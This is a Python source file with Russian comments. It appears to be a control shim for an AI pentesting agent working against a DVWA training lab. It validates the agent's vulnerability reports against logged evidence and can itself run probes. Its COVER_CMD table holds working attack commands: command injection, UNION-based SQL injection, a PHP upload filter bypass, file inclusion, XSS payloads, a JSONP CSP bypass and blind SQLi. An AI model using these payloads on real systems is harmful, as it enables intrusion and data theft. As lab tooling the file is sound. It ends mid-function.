import sqlite3
import subprocess

SYNTAX_GATE = os.environ.get("SHIM_SYNTAX_GATE", "1") == "1"
FORCE_REPORT_MAX = max(0, int(os.environ.get("SHIM_FORCE_REPORT_MAX", "2") or 0))
IMPACT_GATE = os.environ.get("SHIM_IMPACT_GATE", "1") == "1"
SHIM_DB = os.environ.get("SHIM_DB",
                         "/root/.local/share/cyberstrike/cyberstrike.db")

_FORCE_REPORT_STATE = {}

# Явный вывод «ничего не найдено»: форс-регистрация здесь только жгла бы ходы.
_EMPTY_CLAIM = re.compile(
    r"не обнаруж|не выявлен|уязвимостей не|no vulnerabilities|nothing found",
    re.I)


def _final_text(msgs):
    for m in reversed(msgs or []):
        if isinstance(m, dict) and m.get("role") == "assistant":
            return str(m.get("content") or "")
    return ""


def _bash_syntax_error(cmd):
    """Ошибка разбора bash без выполнения команды."""
    try:
        p = subprocess.run(["bash", "-n"], input=cmd, text=True,
                           capture_output=True, timeout=5)
    except Exception:  # noqa: BLE001
        return ""
    if p.returncode == 0:
        return ""
    err = (p.stderr or "").strip()
    line = err.splitlines()[-1] if err else "syntax error"
    return line[:120]


CURL_CMD_RE = re.compile(
    r"(?:^|[|;&(]\s*)(?:sudo\s+|env\s+)?curl\b"
    r"|\bcurl\b(?=\s+-)")


def _curl_without_target(cmd):
    """curl без адреса: такой вызов читает stdin и не делает запрос.

    Считаем только реальный вызов curl (начало команды, после | ; & ( или
    сразу с опцией), а не упоминание слова в тексте (echo/grep/python -c)
    и не текст внутри кавычек.
    Не трогаем команды с переменными и config-файлом: там URL может
    подставляться из окружения.
    """
    bare = re.sub(r"'[^']*'|\"[^\"]*\"", "''", cmd)
    if not CURL_CMD_RE.search(bare):
        return False
    if re.search(r"https?://", cmd) or "$" in cmd or "-K " in cmd \
            or "--config" in cmd:
        return False
    return True


def gate_bash_syntax(tool_calls, data):
    """Этап 5: битая команда заменяется маркером, а не тратит ход."""
    if not tool_calls or not SYNTAX_GATE:
        return tool_calls
    if not _is_mission((data or {}).get("messages") or []):
        return tool_calls
    for tc in tool_calls:
        if not isinstance(tc, dict):
            continue
        fn = tc.get("function") or {}
        raw = fn.get("arguments")
        try:
            d = json.loads(raw) if isinstance(raw, str) else dict(raw or {})
        except Exception:  # noqa: BLE001
            continue
        cmd = d.get("command") if isinstance(d, dict) else None
        if not cmd or not isinstance(cmd, str) or "SHIM_GUARD" in cmd:
            continue
        err = _bash_syntax_error(cmd)
        if err:
            fn["name"] = "bash"
            fn["arguments"] = json.dumps(
                {"command": _guard_cmd("SYNTAX", "bash"),
                 "description": "shim:syntax"}, ensure_ascii=False)
            _policy_log("syntax_gate", "blocked err=%s" % err)
            continue
        if _curl_without_target(cmd):
            fn["name"] = "bash"
            fn["arguments"] = json.dumps(
                {"command": _guard_cmd("CURL_NO_TARGET", "curl"),
                 "description": "shim:no_target"}, ensure_ascii=False)
            _policy_log("syntax_gate", "blocked curl_without_target")
    return tool_calls


# Маркер воздействия в снятой улике (processed_response, в нижнем регистре).
IMPACT_MARKERS = {
    "uid": r"uid=\d+\([^)]+\)",
    "hash": r"5f4dcc3b5aa765d61d8327deb882cf99|"
            r"e99a18c428cb38d5f260853678922e03|"
            r"8d788385431273d11e8b43bb78f3aa41|"
            r"0d107d09f5bbe40cade3de5c71e9e9b7",
    "upload": r"up_ok|sft_upload_ok|dvwa_upload_ok",
    "lfi": r"bond\. james bond|root:x:0:0",
    "jsonp": r'alert\(1\)\(\{"answer"',
    "blind": r"user id exists in the database",
    "brute": r"welcome to the password protected area",
    "javascript": r"well done!",
    "weak_id": r"set-cookie:\s*dvwasession=[0-9a-f]{32}",
    "xss": r"<svg onload=alert\(1\)>|alert\(1\)</script>",
}

# Чем ещё доказуем класс: выполнение загруженного файла даёт uid=, и это
# сильнее самого факта загрузки.
IMPACT_EQUIV = {"upload": ("upload", "uid")}

# Модуль DVWA -> класс маркера. Без этой таблицы _raw_impact искал
# IMPACT_MARKERS["exec"], а маркер называется "uid" — и подстановка
# улик для exec/sqli/fi молча не работала (нашёл тест 10/11/13).
MODULE_CLASS = {
    "exec": "uid",
    "sqli": "hash",
    "sqli_blind": "blind",
    "fi": "lfi",
    "upload": "upload",
    "csp": "jsonp",
    "brute": "brute",
    "javascript": "javascript",
    "weak_id": "weak_id",
    "xss_r": "xss",
    "xss_s": "xss",
    "xss_d": "xss",
}

# Заявка на класс, где воздействие проверяемо. Шаблоны намеренно узкие:
# «исполнение» в описании загрузки или XSS не должно тянуть класс uid.
IMPACT_CLAIM = {
    "uid": r"внедрен\w*\s+команд|инъекц\w*\s+команд|command injection|"
           r"\bos command|\brce\b|\bexec\b|\|\s*id\b",
    "hash": r"sql-?инъекц|\bsql\b|\bunion\b|хеш\w*\s+парол|"
            r"password hash|дамп\w*\s+(баз|табл)",
    "blind": r"\bblind\b|слеп\w*",
    "upload": r"загруз\w*|upload|webshell|веб-?шелл|\.php\.(jpg|jpeg|png|gif)",
    "lfi": r"\blfi\b|локальн\w*\s+включен|включен\w*\s+файл|"
           r"path traversal|/etc/passwd",
    "jsonp": r"\bcsp\b|\bjsonp\b",
    # Шаблоны узкие намеренно: слово «javascript» в описании XSS не должно
    # требовать маркера javascript-модуля.
    "brute": r"брутфорс|brute force|подбор\w*\s+парол|перебор\w*\s+парол",
    "javascript": r"javascript[- ]модул|модул\w*\s+javascript|"
                  r"клиентск\w*\s+проверк|вычисляем\w*\s+токен|well done",
    "weak_id": r"weak_id|weak id|предсказуем\w*\s+(id|идентификатор)|"
               r"слаб\w*\s+идентификатор|dvwasession",
}

# Класс улики по пути запроса: только для сверки заявки с тем, что снято.
PATH_CLASSES = (
    ("upload", r"/upload"),
    ("uid", r"/exec"),
    ("hash", r"/sqli"),
    ("lfi", r"/fi(?:\.php)?$"),
    ("jsonp", r"/csp|/jsonp"),
    ("brute", r"/brute"),
    ("javascript", r"/javascript"),
    ("weak_id", r"/weak_id"),
)


def _claim_classes(d):
    """Классы заявки: по тексту отчёта и по указанному эндпоинту."""
    text = " ".join(str(d.get(k) or "") for k in
                    ("title", "poc", "description")).lower()
    ep = str(d.get("endpoint") or "").lower()
    out = {c for c, rx in IMPACT_CLAIM.items() if re.search(rx, text)}
    out |= {c for c, rx in PATH_CLASSES if re.search(rx, ep)}
    if "blind" in out:
        out.discard("hash")  # у blind-инъекций хешей в ответе не бывает
    return out, text


def _db_evidence(ids):
    """Пути, статусы и маркеры воздействия для списка req_ id."""
    out = {}
    if not ids:
        return out
    q = ("select id, normalized_path, coalesce(response_status,0), "
         "coalesce(processed_response,'') from request where id in (%s)"
         % ",".join("?" * len(ids)))
    # Демон улик пишет строку асинхронно (опрос 0.4 с): сразу после
    # [EVID ...] её может ещё не быть, и гейт зря счёл бы заявку пустой.
    for _ in range(4):
        try:
            con = sqlite3.connect("file:%s?mode=ro" % SHIM_DB, uri=True,
                                  timeout=3)
            try:
                for row in con.execute(q, tuple(ids)):
                    out[row[0]] = {"path": row[1] or "/", "status": row[2],
                                   "meta": row[3] or ""}
            finally:
                con.close()
            if len(out) >= len(ids):
                break
        except Exception:  # noqa: BLE001
            pass
        time.sleep(0.4)
    return out


REPORT_MODULE = re.compile(
    r"\b(xss_s|xss_r|xss_d|sqli_blind|sqli|brute|exec|csrf|upload|csp|"
    r"javascript|weak_id|fi)\b", re.I)


def _norm_endpoint(ep):
    """Путь эндпоинта: снять метод, домен и query, привести к /path."""
    ep = str(ep or "").strip()
    if not ep:
        return ""
    m = re.match(r"^(GET|POST|PUT|PATCH|DELETE|HEAD|OPTIONS)\s+(.+)$",
                 ep, re.I)
    if m:
        ep = m.group(2).strip()
    m = re.match(r"^https?://[^/]+(/.*)$", ep, re.I)
    if m:
        ep = m.group(1)
    ep = ep.split("?", 1)[0].split("#", 1)[0].strip()
    if not ep:
        return ""
    if not ep.startswith("/"):
        ep = "/" + ep
    return ep


def _module_root(path):
    """Корень модуля в пути: /vulnerabilities/sqli/... → vulnerabilities/sqli."""
    segs = [s for s in str(path or "/").split("?", 1)[0].split("/") if s]
    return tuple(segs[:2])


def _infer_endpoint(paths):
    """Endpoint из улик: общий корень модуля, иначе пустая строка."""
    roots = {_module_root(p) for p in paths if p}
    if len(roots) != 1:
        return ""
    root = roots.pop()
    if len(root) < 2:
        return ""
    return "/" + "/".join(root) + "/"


def gate_report_shape(tool_calls, data):
    """Форма отчёта: JSON, endpoint и улики из этого же модуля.

    Дефекты живых прогонов: t29 — битый JSON и пустой endpoint при
    уликах от brute; t29b — пять отчётов подряд без endpoint, все
    отклонены, находки потеряны. Поэтому гейт не только запрещает, но
    и чинит: снимает метод/домен с endpoint, а при его отсутствии
    выводит путь из улик. Блокирует только то, что нельзя починить
    безопасно: битый JSON, улики чужой сессии, улики другого модуля.
    """
    if not tool_calls:
        return tool_calls
    msgs = (data or {}).get("messages") or []
    if not _is_mission(msgs):
        return tool_calls
    sid = _mission_sid(data)
    for tc in tool_calls:
        if not isinstance(tc, dict):
            continue
        fn = tc.get("function") or {}
        if fn.get("name") != "report_vulnerability":
            continue
        raw = fn.get("arguments")
        try:
            d = json.loads(raw) if isinstance(raw, str) else dict(raw or {})
        except Exception:  # noqa: BLE001
            fn["name"] = "bash"
            fn["arguments"] = json.dumps(
                {"command": _guard_cmd("BAD_JSON", "report"),
                 "description": "shim:bad_json"}, ensure_ascii=False)
            _policy_log("report_shape", "denied=bad_json")
            continue
        if not isinstance(d, dict):
            continue
        ids = d.get("evidence_request_ids") or []
        if isinstance(ids, (str, int)):
            ids = [ids]
        ids = [str(i) for i in ids]
        if ids and sid:
            owners = _req_sessions(ids)
            foreign = sorted({s for s in owners.values() if s != sid})
            if foreign and len(owners) < len(ids):
                pass  # часть id ещё не доехала до базы — не наказываем
            elif foreign:
                fn["name"] = "bash"
                fn["arguments"] = json.dumps(
                    {"command": _guard_cmd("EVIDENCE_FOREIGN",
                                           foreign[0][-6:]),
                     "description": "shim:evidence_foreign"},
                    ensure_ascii=False)
                _policy_log("report_shape", "denied=foreign session=%s"
                            % foreign[0][-6:])
                continue
        facts = _db_evidence(ids) if ids else {}
        paths = [f["path"] for f in facts.values() if f.get("path")]
        # Отчёт про xss_s с уликой от brute — это потерянная находка
        # или подгонка; регистрировать нельзя.
        mods = {m.lower() for m in REPORT_MODULE.findall(
            " ".join(str(d.get(k) or "") for k in
                     ("title", "description", "endpoint")))}
        if mods and paths:
            if not any(any(m in p.lower() for m in mods) for p in paths):
                fn["name"] = "bash"
                fn["arguments"] = json.dumps(
                    {"command": _guard_cmd("EVIDENCE_MODULE", "report"),
                     "description": "shim:module_mismatch"},
                    ensure_ascii=False)
                _policy_log("report_shape", "denied=module_mismatch mods=%s"
                            " path=%s" % (",".join(sorted(mods)),
                                          paths[0][:60]))
                continue
        ep = _norm_endpoint(d.get("endpoint"))
        if not ep:
            ep = _infer_endpoint(paths)
            if ep:
                d["endpoint"] = ep
                _policy_log("report_shape", "fixed_endpoint=%s source=evidence"
                            % ep)
        if not ep:
            fn["name"] = "bash"
            fn["arguments"] = json.dumps(
                {"command": _guard_cmd("NO_ENDPOINT", "report"),
                 "description": "shim:no_endpoint"}, ensure_ascii=False)
            _policy_log("report_shape", "denied=no_endpoint title=%s"
                        % str(d.get("title"))[:40])
            continue
        d["endpoint"] = ep
        # Этап 13: глубина воздействия по уликам этой заявки.
        try:
            d["exploit_level"] = _exploit_level(ids, ep)
        except Exception:  # noqa: BLE001
            pass
        if isinstance(raw, str):
            fn["arguments"] = json.dumps(d, ensure_ascii=False)
    return tool_calls


def _raw_impact(meta, mod):
    """Сырой маркер воздействия в теле улики.

    Демон спула пишет impact= асинхронно (опрос 0.4 с), и сразу после
    запроса поля может ещё не быть. Поэтому проверяем и сам признак:
    uid=, Bond, Welcome, Well done, Set-Cookie dvwaSession.
    """
    if not meta or not mod:
        return False
    cls = MODULE_CLASS.get(mod, mod)
    for name in IMPACT_EQUIV.get(cls, (cls,)):
        rx = IMPACT_MARKERS.get(name)
        if rx and re.search(rx, meta, re.I):
            return True
    return False


def _db_req_impact(path, sid):
    """Последняя улика по этому модулю с маркером воздействия.

    Этап 11: подставляем только подтверждённую улику. Если воздействия
    не было, возвращаем None — пусть срабатывает запрет, а не выдумка.
    """
    mod = _module_of_path(path)
    if not mod or not sid:
        return None
    try:
        con = sqlite3.connect("file:%s?mode=ro" % SHIM_DB, uri=True,
                              timeout=3)
        try:
            rows = con.execute(
                "select id, normalized_path, coalesce(processed_response,'')"
                " from request where session_id=? "
                "order by time_created desc", (sid,)).fetchall()
        finally:
            con.close()
    except Exception:  # noqa: BLE001
        return None
    for rid, p, meta in rows:
        if _module_of_path(p) != mod:
            continue
        if "impact=" in (meta or "") or _raw_impact(meta, mod):
            return rid
    return None


def gate_evidence_fill(tool_calls, data):
    """Этап 11: подставляет реальную улику, если модель не указала id.

    t33–t36: модель регистрировала находку без evidence_request_ids или с
    выдуманными, вызов блокировался и находка терялась. Теперь, если в
    сессии есть запрос по этому модулю с маркером воздействия, id
    подставляется. Без маркера подстановки нет: иначе гейт сам создавал
    бы ложные находки.
    """
    if not tool_calls:
        return tool_calls
    msgs = (data or {}).get("messages") or []
    if not _is_mission(msgs):
        return tool_calls
    sid = _mission_sid(data)
    if not sid:
        return tool_calls
    for tc in tool_calls:
        if not isinstance(tc, dict):
            continue
        fn = tc.get("function") or {}
        if fn.get("name") != "report_vulnerability":
            continue
        raw = fn.get("arguments")
        try:
            d = json.loads(raw) if isinstance(raw, str) else dict(raw or {})
        except Exception:  # noqa: BLE001
            continue
        if not isinstance(d, dict):
            continue
        ids = d.get("evidence_request_ids") or []
        if isinstance(ids, (str, int)):
            ids = [ids]
        ids = [str(i) for i in ids if i]
        if ids:
            continue
        rid = _db_req_impact(d.get("endpoint") or "", sid)
        if not rid:
            continue
        d["evidence_request_ids"] = [rid]
        fn["arguments"] = json.dumps(d, ensure_ascii=False)
        _policy_log("evidence_fill", "endpoint=%s -> %s"
                    % (str(d.get("endpoint"))[:40], rid[-6:]))
    return tool_calls


DEEP_MARKERS = ("root:x:0:0", "bond. james bond")


def _exploit_level(ids, endpoint):
    """Этап 13: глубина воздействия 0–3.

    0 — запроса нет; 1 — запрос без маркера; 2 — маркер воздействия
    (uid=, хеш, загрузка, blind exists); 3 — пост-эксплуатация (чтение
    локального файла, выполнение загруженного кода).
    """
    if not ids:
        return 0
    facts = _db_evidence(ids)
    if not facts:
        return 0
    mod = _module_of_path(endpoint)
    best = 0
    for f in facts.values():
        meta = (f.get("meta") or "").lower()
        if not meta:
            best = max(best, 1)
            continue
        if "impact=" not in meta and not _raw_impact(meta, mod):
            best = max(best, 1)
            continue
        if any(m in meta for m in DEEP_MARKERS):
            best = max(best, 3)
        else:
            best = max(best, 2)
    return best


def _req_sessions(ids):
    out = {}
    try:
        con = sqlite3.connect("file:%s?mode=ro" % SHIM_DB, uri=True,
                              timeout=3)
        try:
            q = ("select id, session_id from request where id in (%s)"
                 % ",".join("?" * len(ids)))
            for rid, s in con.execute(q, tuple(ids)):
                out[rid] = s
        finally:
            con.close()
    except Exception:  # noqa: BLE001
        return {}
    return out


def _has_impact(cls, meta):
    for m in IMPACT_EQUIV.get(cls, (cls,)):
        if ("impact=%s" % m) in meta or re.search(IMPACT_MARKERS[m], meta):
            return True
    return False


def gate_impact_marker(tool_calls, data):
    """Этап 14: высокий уровень требует маркера воздействия в улике.

    Выполненный, но не подтверждённый запрос (POST exec дал 200, а uid=
    никто не проверил) — это детект, а не эксплуатация. Если заголовок и
    poc относят находку к классу с проверяемым воздействием, в улике
    обязан быть маркер (uid=, хеш пароля, UP_OK, содержимое файла).
    """
    if not tool_calls or not IMPACT_GATE:
        return tool_calls
    if not _is_mission((data or {}).get("messages") or []):
        return tool_calls
    for tc in tool_calls:
        if not isinstance(tc, dict):
            continue
        fn = tc.get("function") or {}
        if fn.get("name") != "report_vulnerability":
            continue
        raw = fn.get("arguments")
        try:
            d = json.loads(raw) if isinstance(raw, str) else dict(raw or {})
        except Exception:  # noqa: BLE001
            continue
        ids = d.get("evidence_request_ids") or []
        if not isinstance(ids, list) or not ids:
            continue
        facts = _db_evidence([str(i) for i in ids])
        if not facts:
            continue
        meta = " ".join(f["meta"] for f in facts.values()).lower()
        paths = ",".join(f["path"] for f in facts.values())
        claims, _text = _claim_classes(d)
        if not claims:
            continue  # XSS/CSRF/брутфорс: серверного маркера не требуется
        missing = [c for c in sorted(claims) if not _has_impact(c, meta)]
        if not missing:
            continue
        fn["name"] = "bash"
        fn["arguments"] = json.dumps(
            {"command": _guard_cmd("CLAIM_NO_IMPACT", missing[0]),
             "description": "shim:impact"}, ensure_ascii=False)
        _policy_log("impact_gate", "denied=%s path=%s claim=%s"
                    % (",".join(missing), paths[:60],
                       ",".join(sorted(claims))))
        break
    return tool_calls


def _session_evidence(sid):
    """(всего улик 200 по содержательным путям, есть ли уже находка)."""
    try:
        con = sqlite3.connect("file:%s?mode=ro" % SHIM_DB, uri=True,
                              timeout=3)
        try:
            ev = con.execute(
                "select count(*) from request where session_id=? and "
                "coalesce(response_status,0)=200 and normalized_path not in "
                "('/', '/index.php', '/login.php', '/security.php')",
                (sid,)).fetchone()[0]
            vul = con.execute(
                "select count(*) from vulnerability where session_id=?",
                (sid,)).fetchone()[0]
            return int(ev), int(vul)
        finally:
            con.close()
    except Exception:  # noqa: BLE001
        return 0, 0


def _read_text(path):
    try:
        return open(path, encoding="utf-8").read().strip()
    except OSError:
        return ""


def _session_exists(sid):
    if not sid:
        return False
    try:
        con = sqlite3.connect("file:%s?mode=ro" % SHIM_DB, uri=True,
                              timeout=3)
        try:
            return bool(con.execute("select 1 from session where id=?",
                                    (sid,)).fetchone())
        finally:
            con.close()
    except Exception:  # noqa: BLE001
        return False


_RID_RE = re.compile(r"req_[0-9A-Za-z]{1,40}")


def _sid_by_req(msgs):
    """Сессия по последнему req_ id из истории диалога.

    Панель не присылает id сессии, зато каждый результат bash содержит
    строку [EVID req_...] — а req_ id уникален и лежит в request вместе
    с session_id. Это единственный признак, привязанный именно к тому
    диалогу, который сейчас обрабатывается.
    """
    ids = []
    for m in msgs or []:
        if not isinstance(m, dict):
            continue
        c = m.get("content")
        if isinstance(c, str):
            ids += _RID_RE.findall(c)
        elif isinstance(c, list):
            for part in c:
                if isinstance(part, dict) and isinstance(part.get("text"), str):
                    ids += _RID_RE.findall(part["text"])
    if not ids:
        return ""
    ids = list(dict.fromkeys(ids))[-20:]
    try:
        con = sqlite3.connect("file:%s?mode=ro" % SHIM_DB, uri=True,
                              timeout=3)
        try:
            row = con.execute(
                "select session_id from request where id in (%s) "
                "order by rowid desc limit 1"
                % ",".join("?" * len(ids)), tuple(ids)).fetchone()
        finally:
            con.close()
        return str(row[0]) if row else ""
    except Exception:  # noqa: BLE001
        return ""


def _mission_sid(data):
    """Сессия ТЕКУЩЕЙ миссии, а не просто свежая запись в базе.

    История ошибок: сначала брали последнюю сессию с запросом за 15 минут
    и нуджили чужую зависшую миссию; потом файл /tmp/cs_evid_session —
    но панель иногда повторяет запрос старой сессии, пока раннер уже
    пишет файл новой, и форс уходил в чужой поток. Теперь основной
    признак — req_ id из сообщений: он однозначно принадлежит этому
    диалогу.

    t34: на 72k токенов панель обрезала историю, req_ id в сообщениях
    исчезли, и форс-отчёт не включился, хотя улики с impact= были.
    Поэтому при активном флаге миссии допускается fallback на файл
    сессии раннера: флаг ставит только run_one.sh на время прогона.
    """
    msgs = (data or {}).get("messages") or []
    for m in msgs:
        if isinstance(m, dict):
            for key in ("session_id", "sessionID", "sessionId"):
                if m.get(key):
                    return str(m[key])
    for key in ("session_id", "sessionID", "sessionId"):
        if isinstance(data, dict) and data.get(key):
            return str(data[key])
    sid = _sid_by_req(msgs)
    if sid:
        return sid
    if os.path.exists("/tmp/cs_evid_mission"):
        try:
            with open("/tmp/cs_evid_session", encoding="utf-8") as f:
                s = f.read().strip()
            if s.startswith("ses_"):
                _policy_log("mission_sid", "fallback=file %s" % s[-6:])
                return s
        except OSError:
            pass
    return None


CLAIM_RE = re.compile(
    r"уязвим|подтвержд|эксплуатир|найдена|обнаружена|получен\w*\s+(uid|хеш)|"
    r"vulnerable|confirmed|exploited", re.I)
NEG_RE = re.compile(
    r"не\s+(уязвим|подтвержд|обнаруж|найден)|закрыт|отсутству|не\s+удалось|"
    r"not\s+vulnerable|no\s+vulnerab", re.I)


def _claimed_modules(text):
    """Модули, по которым в тексте есть утверждение об уязвимости.

    Строки с отрицанием («csrf не уязвим», «закрыто») отбрасываются:
    иначе гейт требовал бы отчёт по каждому упомянутому модулю.
    """
    out = set()
    for line in str(text or "").splitlines():
        if not CLAIM_RE.search(line) or NEG_RE.search(line):
            continue
        for m in REPORT_MODULE.findall(line):
            out.add(m.lower())
    return out


def _claimed_unreported(sid, text):
    """Этап 10: заявлено в тексте, но нет записи в базе.

    t33: модель написала «проверены все 13, уязвимы fi и sqli», а в базе
    было две других находки. Теперь такой текст не закрывает миссию:
    по каждому заявленному модулю с реальным запросом 200 выдаётся
    NEED_REPORT, пока отчёт не появится.
    """
    claimed = _claimed_modules(text)
    if not claimed:
        return []
    touched = _touched_modules(sid)
    try:
        con = sqlite3.connect("file:%s?mode=ro" % SHIM_DB, uri=True,
                              timeout=3)
        try:
            reported = set()
            for (ep,) in con.execute(
                    "select coalesce(endpoint,'') from vulnerability "
                    "where session_id=?", (sid,)):
                m = _module_of_path(ep)
                if m:
                    reported.add(m)
        finally:
            con.close()
    except Exception:  # noqa: BLE001
        return []
    order = {m: i for i, m in enumerate(COVER_ORDER)}
    return sorted(claimed & touched - reported,
                  key=lambda m: order.get(m, 99))


def _impact_modules_unreported(sid):
    """Модули, где улика несёт маркер воздействия, а находки ещё нет.

    t31: покрытие 13/13, но зарегистрированы только exec и xss_s —
    fi/sqli/csp с маркерами uid/lfi/hash/jsonp остались без отчёта.
    """
    have, reported = {}, set()
    try:
        con = sqlite3.connect("file:%s?mode=ro" % SHIM_DB, uri=True,
                              timeout=3)
        try:
            for p, pr in con.execute(
                    "select normalized_path, processed_response from request "
                    "where session_id=? and processed_response like '%%impact=%%'",
                    (sid,)):
                m = _module_of_path(p)
                if m:
                    have[m] = str(pr or "")
            for (ep,) in con.execute(
                    "select coalesce(endpoint,'') from vulnerability "
                    "where session_id=?", (sid,)):
                m = _module_of_path(ep)
                if m:
                    reported.add(m)
        finally:
            con.close()
    except Exception:  # noqa: BLE001
        return []
    order = {m: i for i, m in enumerate(COVER_ORDER)}
    return sorted(set(have) - reported, key=lambda m: order.get(m, 99))


def force_report_call(data):
    """Этап 9: миссия не завершается без регистрации при наличии улик.

    Сначала — по каждому модулю с маркером воздействия (NEED_REPORT:
    <модуль>), затем общий форс, если находок нет совсем.
    """
    if FORCE_REPORT_MAX <= 0:
        return None
    msgs = (data or {}).get("messages") or []
    if not _is_mission(msgs):
        return None
    sid = _mission_sid(data)
    if not sid:
        return None
    ev, vul = _session_evidence(sid)
    if ev < 1:
        return None
    pend = [m for m in _impact_modules_unreported(sid)
            if _FORCE_REPORT_STATE.get(sid + "|" + m, 0) < FORCE_REPORT_MAX]
    if not pend:
        # Этап 10: текст заявляет уязвимость, а записи нет.
        pend = [m for m in _claimed_unreported(sid, _final_text(msgs))
                if _FORCE_REPORT_STATE.get(sid + "|claim|" + m, 0)
                < FORCE_REPORT_MAX]
        for m in pend:
            _FORCE_REPORT_STATE[sid + "|claim|" + m] = 1
        if pend:
            _policy_log("claim_text", "sid=%s modules=%s"
                        % (sid[-6:], ",".join(pend)))
    if pend:
        mod = pend[0]
        key = sid + "|" + mod
        _FORCE_REPORT_STATE[key] = _FORCE_REPORT_STATE.get(key, 0) + 1
        _policy_log("force_report", "sid=%s module=%s evidence=%d attempt=%d"
                    % (sid[-6:], mod, ev, _FORCE_REPORT_STATE[key]))
        return {"index": 0, "id": "call_shim_force", "type": "function",
                "function": {"name": "bash",
                             "arguments": json.dumps(
                                 {"command": _guard_cmd("NEED_REPORT", mod),
                                  "description": "shim:need_report_" + mod},
                                 ensure_ascii=False)}}
    if _EMPTY_CLAIM.search(_final_text(msgs)):
        return None
    if vul > 0 or _FORCE_REPORT_STATE.get(sid, 0) >= FORCE_REPORT_MAX:
        return None
    _FORCE_REPORT_STATE[sid] = _FORCE_REPORT_STATE.get(sid, 0) + 1
    _policy_log("force_report", "sid=%s evidence=%d attempt=%d"
                % (sid[-6:], ev, _FORCE_REPORT_STATE[sid]))
    return {"index": 0, "id": "call_shim_force", "type": "function",
            "function": {"name": "bash",
                         "arguments": json.dumps(
                             {"command": _guard_cmd("NEED_REPORT",
                                                    str(ev)),
                              "description": "shim:need_report"},
                             ensure_ascii=False)}}


COVER_ORDER = (
    "brute", "exec", "csrf", "fi", "upload", "sqli", "sqli_blind",
    "xss_r", "xss_s", "xss_d", "csp", "javascript", "weak_id",
)
COVER_MAX = max(0, int(os.environ.get("SHIM_COVER_MAX", "40") or 0))
_COVER_STATE = {}
_COVER_NUDGE = {}
COVER_BASE = os.environ.get("SHIM_COVER_BASE", "http://194.247.183.45:8081")

# Канонические пробы. Первый раз модуль только называется (маркер
# COVER_NEXT), второй — шим сам выполняет пробу: слабые модели не
# доходят до 13 модулей ни по промпту, ни по маркеру (t29b/t29c/t29d:
# 2–5 модулей и циклы). Проба даёт реальную улику, решение «уязвим/
# закрыто» и отчёт остаются за моделью.
COVER_CMD = {
    # high.php читает $_GET['Login'], не POST: вход только через query.
    "brute": "T=$(curl -s -b /tmp/c.txt 'B/vulnerabilities/brute/' | "
             "sed -n \"s/.*name='user_token' value='\\([^']*\\)'.*/\\1/p\" | "
             "head -1); curl -s -b /tmp/c.txt "
             "\"B/vulnerabilities/brute/?username=admin&password=password"
             "&Login=Login&user_token=$T\"",
    "exec": "curl -s -b /tmp/c.txt --data-urlencode 'ip=127.0.0.1|id' "
            "--data 'Submit=Submit' 'B/vulnerabilities/exec/'",
    "csrf": "curl -s -b /tmp/c.txt 'B/vulnerabilities/csrf/'",
    "fi": "curl -s -b /tmp/c.txt "
          "'B/vulnerabilities/fi/?page=file:///var/www/html/hackable/flags/fi.php'",
    # high проверяет расширение по имени: нужен .php.jpg и GIF-заголовок.
    "upload": "printf 'GIF89a<?php echo 7; ?>' > /tmp/p.php.jpg; "
              "curl -s -b /tmp/c.txt -F 'uploaded=@/tmp/p.php.jpg;type=image/jpeg' "
              "-F 'Upload=Upload' 'B/vulnerabilities/upload/'",
    "sqli": "curl -s -b /tmp/c.txt --data-urlencode \"id=1' UNION SELECT "
            "user,password FROM users-- -\" "
            "'B/vulnerabilities/sqli/session-input.php' >/dev/null; "
            "curl -s -b /tmp/c.txt 'B/vulnerabilities/sqli/'",
    "sqli_blind": "SID=$(awk '$6==\"PHPSESSID\"{print $7}' /tmp/c.txt | "
                  "tail -1); curl -s -b \"PHPSESSID=$SID; security=high; "
                  "id=1' AND '1'='1\" 'B/vulnerabilities/sqli_blind/'; "
                  "printf '\\n----\\n'; curl -s -b \"PHPSESSID=$SID; "
                  "security=high; id=1' AND '1'='2\" "
                  "'B/vulnerabilities/sqli_blind/'",
    # high режет <script>, но не <svg onload>.
    "xss_r": "curl -s -b /tmp/c.txt "
             "'B/vulnerabilities/xss_r/?name=%3Csvg%20onload%3Dalert(1)%3E'",
    "xss_s": "curl -s -b /tmp/c.txt --data 'txtName=%3Csvg%20onload%3D"
             "alert(1)%3E&mtxMessage=hi&btnSign=Sign+Guestbook' "
             "'B/vulnerabilities/xss_s/' >/dev/null; "
             "curl -s -b /tmp/c.txt 'B/vulnerabilities/xss_s/'",
    # high отдаёт 302: в улике нужны заголовки, а не тело.
    "xss_d": "curl -s -i -b /tmp/c.txt "
             "'B/vulnerabilities/xss_d/?default=%3Cscript%3Ealert(1)%3C/script%3E'",
    "csp": "curl -s -b /tmp/c.txt "
           "'B/vulnerabilities/csp/source/jsonp.php?callback=alert(1)'",
    # Проверка high: phrase == success, token = sha256(sha256("XX"+
    # strrev("success"))+"ZZ").
    "javascript": "curl -s -b /tmp/c.txt --data 'phrase=success&token="
                  "ec7ef8687050b6fe803867ea696734c67b541dfafb286a0b1239f42ac5b0aa84"
                  "&send=Submit' 'B/vulnerabilities/javascript/'",
    # -i: новый dvwaSession виден только в заголовке Set-Cookie.
    "weak_id": "curl -s -i -b /tmp/c.txt --data 'Generate=Generate' "
               "'B/vulnerabilities/weak_id/'",
}


def _module_of_path(p):
    """Модуль DVWA по пути запроса; None для страниц входа/индекса."""
    p = str(p or "").lower()
    if "/sqli_blind" in p:
        return "sqli_blind"
    if "/sqli/session-input" in p:
        return ""  # подготовка сессии, а не проверка модуля
    for m in ("brute", "exec", "csrf", "upload", "sqli", "xss_r", "xss_s",
              "xss_d", "csp", "javascript", "weak_id"):
        if "/" + m in p:
            return m
    if "/fi" in p:
        return "fi"
    return ""


def _touched_modules(sid):
    out = set()
    try:
        con = sqlite3.connect("file:%s?mode=ro" % SHIM_DB, uri=True,
                              timeout=3)
        try:
            for (p,) in con.execute(
                    "select normalized_path from request where session_id=? "
                    "and coalesce(response_status,0)=200", (sid,)):
                m = _module_of_path(p)
                if m:
                    out.add(m)
        finally:
            con.close()
    except Exception:  # noqa: BLE001
        return out
    return out


def _cover_call(sid):
    """Следующий шаг покрытия: маркер COVER_NEXT или готовая проба."""
    if COVER_MAX <= 0 or not sid:
        return None
    if _COVER_STATE.get(sid, 0) >= COVER_MAX:
        return None
    touched = _touched_modules(sid)
    missing = [m for m in COVER_ORDER if m not in touched]
    if not missing:
        return None
    _COVER_STATE[sid] = _COVER_STATE.get(sid, 0) + 1
    nxt = missing[0]
    per = _COVER_NUDGE.setdefault(sid, {})
    per[nxt] = per.get(nxt, 0) + 1
